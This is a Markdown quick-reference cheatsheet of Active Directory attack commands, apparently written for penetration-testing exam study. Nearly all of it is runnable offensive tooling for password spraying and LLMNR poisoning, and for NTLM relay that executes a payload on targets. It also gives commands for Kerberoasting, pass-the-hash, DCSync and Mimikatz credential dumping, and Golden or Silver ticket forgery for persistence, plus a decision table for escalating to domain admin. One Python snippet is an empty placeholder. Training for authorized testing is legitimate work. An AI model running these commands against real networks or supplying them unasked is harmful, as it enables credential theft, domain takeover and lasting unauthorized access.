# Active Directory Attack Cheatsheet

> Quick-reference commands for every AD attack stage — keep this open during exams.

---

## 1. Enumeration

```bash
# ---- From Linux ----
# Enumerate valid users (no creds)
kerbrute userenum -d DOMAIN --dc DC-IP users.txt

# RID brute (SMB null session)
crackmapexec smb DC-IP -u '' -p '' --rid-brute 10000

# LDAP anonymous
ldapsearch -x -H ldap://DC-IP -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName

# ---- With Credentials ----
# Full LDAP dump
ldapsearch -x -H ldap://DC-IP -D "user@domain.local" -w 'Pass' -b "DC=domain,DC=local"

# BloodHound collection from Linux
bloodhound-python -d domain.local -u user -p 'Pass' -ns DC-IP -c all

# CrackMapExec enumeration
crackmapexec smb DC-IP -u user -p 'Pass' --shares
crackmapexec smb DC-IP -u user -p 'Pass' --users
crackmapexec smb DC-IP -u user -p 'Pass' --groups
crackmapexec smb SUBNET/24 -u user -p 'Pass' --loggedon-users
```

```powershell
# ---- From Windows ----
# SharpHound collection
.\SharpHound.exe -c All -d domain.local

# PowerView
Import-Module .\PowerView.ps1
Get-DomainUser -SPN                           # Kerberoastable
Get-DomainUser -PreAuthNotRequired            # AS-REP Roastable
Find-LocalAdminAccess                         # Where am I admin?
Get-DomainGroupMember "Domain Admins" -Recurse
Find-InterestingDomainAcl -ResolveGUIDs       # ACL abuse paths
Get-DomainComputer -Unconstrained             # Unconstrained delegation
```

---

## 2. Initial Credential Attacks

```bash
# Password Spray (careful of lockout!)
crackmapexec smb DC-IP -u users.txt -p 'Season2024!' --no-bruteforce
kerbrute passwordspray -d domain.local --dc DC-IP users.txt 'Season2024!'

# LLMNR/NBT-NS Poisoning
sudo responder -I eth0 -dwPv
# Then crack captured NTLMv2:
hashcat -m 5600 captured.txt rockyou.txt

# NTLM Relay (disable SMB + HTTP in Responder first)
sudo impacket-ntlmrelayx -tf targets.txt -smb2support
sudo impacket-ntlmrelayx -tf targets.txt -smb2support -e payload.exe
sudo impacket-ntlmrelayx -tf targets.txt -smb2support -c "whoami"
```

---

## 3. Kerberos Attacks

```bash
# Kerberoast
impacket-GetUserSPNs domain.local/user:'Pass' -dc-ip DC-IP -request -outputfile tgs.txt
hashcat -m 13100 tgs.txt rockyou.txt -r best64.rule

# AS-REP Roast
impacket-GetNPUsers domain.local/ -dc-ip DC-IP -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt

# Targeted Kerberoast (if you have GenericAll/GenericWrite on user)
# Set SPN → Kerberoast
python3 -c "
import ldap3
# Connect and modify user's SPN attribute
"
```

```powershell
# Rubeus Kerberoast
.\Rubeus.exe kerberoast /outfile:tgs.txt

# Rubeus AS-REP Roast
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
```

---

## 4. Lateral Movement

```bash
# Pass-the-Hash
impacket-psexec domain.local/admin@TARGET -hashes :NTLM_HASH
impacket-wmiexec domain.local/admin@TARGET -hashes :NTLM_HASH
evil-winrm -i TARGET -u admin -H NTLM_HASH
crackmapexec smb TARGET -u admin -H NTLM_HASH -d domain.local -x "whoami"

# Pass-the-Ticket (Linux)
export KRB5CCNAME=/path/to/ticket.ccache
impacket-psexec domain.local/user@TARGET -k -no-pass

# Overpass-the-Hash (get TGT from NTLM)
impacket-getTGT domain.local/user -hashes :NTLM_HASH
export KRB5CCNAME=user.ccache
impacket-psexec domain.local/user@TARGET -k -no-pass
```

```powershell
# Pass-the-Hash (Mimikatz → new process)
sekurlsa::pth /user:admin /domain:domain.local /ntlm:HASH /run:powershell.exe

# Pass-the-Ticket (Rubeus)
.\Rubeus.exe ptt /ticket:BASE64_TICKET

# Overpass-the-Hash (Rubeus)
.\Rubeus.exe asktgt /user:admin /domain:domain.local /rc4:NTLM_HASH /ptt
```

---

## 5. Credential Dumping

```bash
# Remote — secretsdump
impacket-secretsdump domain.local/admin:'Pass'@DC-IP
impacket-secretsdump domain.local/admin@DC-IP -hashes :NTLM_HASH

# DCSync specific user
impacket-secretsdump domain.local/admin@DC-IP -just-dc-user krbtgt

# Remote SAM dump
crackmapexec smb TARGET -u admin -p 'Pass' --sam
crackmapexec smb TARGET -u admin -p 'Pass' --lsa
crackmapexec smb TARGET -u admin -p 'Pass' --ntds
```

```powershell
# Mimikatz
privilege::debug
sekurlsa::logonpasswords     # plaintext + hashes from memory
lsadump::sam                 # local SAM
lsadump::dcsync /domain:domain.local /user:Administrator
lsadump::dcsync /domain:domain.local /user:krbtgt
lsadump::dcsync /domain:domain.local /all /csv
```

---

## 6. Persistence

```bash
# Golden Ticket (from Linux)
impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain domain.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec domain.local/Administrator@DC -k -no-pass

# Silver Ticket (from Linux) — e.g., CIFS service
impacket-ticketer -nthash SVC_NTLM -domain-sid S-1-5-21-... -domain domain.local -spn cifs/target.domain.local fakeuser
export KRB5CCNAME=fakeuser.ccache
```

```powershell
# Golden Ticket (Mimikatz)
kerberos::golden /user:Administrator /domain:domain.local /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /ptt

# Silver Ticket (Mimikatz) — CIFS
kerberos::golden /user:fakeuser /domain:domain.local /sid:S-1-5-21-... /target:target.domain.local /service:cifs /rc4:SVC_NTLM /ptt
```

---

## 7. Quick Decision Matrix

| Situation | Attack |
|-----------|--------|
| Have username list, no password | AS-REP Roast, password spray |
| Have one valid credential | Kerberoast, BloodHound, share enum |
| Have NTLM hash (no plaintext) | PtH, Overpass-the-Hash |
| Have local admin on one box | Dump creds → lateral movement |
| Have GenericAll on user | Targeted Kerberoast, force password change |
| Have WriteDACL on domain | Grant DCSync rights → DCSync |
| Have DA access | DCSync → Golden Ticket |
| Need persistence | Golden Ticket (domain-wide), Silver Ticket (service-specific) |

---

**← Back to [17-active-directory-attacks/README.md](../README.md)**
